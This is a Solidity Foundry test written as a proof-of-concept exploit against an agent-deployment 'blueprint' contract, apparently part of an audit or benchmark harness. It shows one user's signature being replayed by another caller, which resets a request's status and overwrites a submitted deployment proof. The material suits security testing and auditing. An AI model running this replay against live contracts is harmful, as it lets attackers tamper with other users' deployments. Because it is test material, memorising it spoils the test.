// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L12_r1 is ExhibitHarness {
    function exploit() internal override {
        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);
        address worker = workerAddress;

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();

        bytes32 requestID = _createAgent(alice, worker);

        _setWorkerKey(worker, hex"01");

        string memory cfg = "config1";
        string memory url = "app.crestal.network";
        (bytes memory sig, address signer) = generateSignature(projectId, cfg, url);
        assertEq(signer, alice, "signer mismatch");

        _update(alice, requestID, cfg, sig);

        _setWorkerKey(worker, hex"02");
        assertEq(
            keccak256(blueprint.getWorkerPublicKey(worker)),
            keccak256(hex"02"),
            "worker key not rotated"
        );

        _submitProof(worker, requestID, "proof1");
        assertEq(uint256(_status(requestID)), 5, "not GeneratedProof");

        _update(bob, requestID, cfg, sig);
        assertEq(uint256(_status(requestID)), 2, "status not reset to Pickup");

        _submitProof(worker, requestID, "proof2");
        assertEq(blueprint.getDeploymentProof(requestID), "proof2", "proof not overwritten");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createAgent(address alice, address worker) private returns (bytes32) {
        vm.prank(alice);
        return blueprint.createAgentWithToken(
            projectId, "proposal", worker, "server", address(mockToken)
        );
    }

    function _setWorkerKey(address worker, bytes memory key) private {
        vm.prank(worker);
        blueprint.setWorkerPublicKey(key);
    }

    function _update(address caller, bytes32 requestID, string memory cfg, bytes memory sig) private {
        vm.prank(caller);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, cfg, sig
        );
    }

    function _submitProof(address worker, bytes32 requestID, string memory proof) private {
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, requestID, proof);
    }

    function _status(bytes32 requestID) private view returns (uint8 s) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status call failed");
        address deployWorker;
        (s, deployWorker) = abi.decode(data, (uint8, address));
    }
}
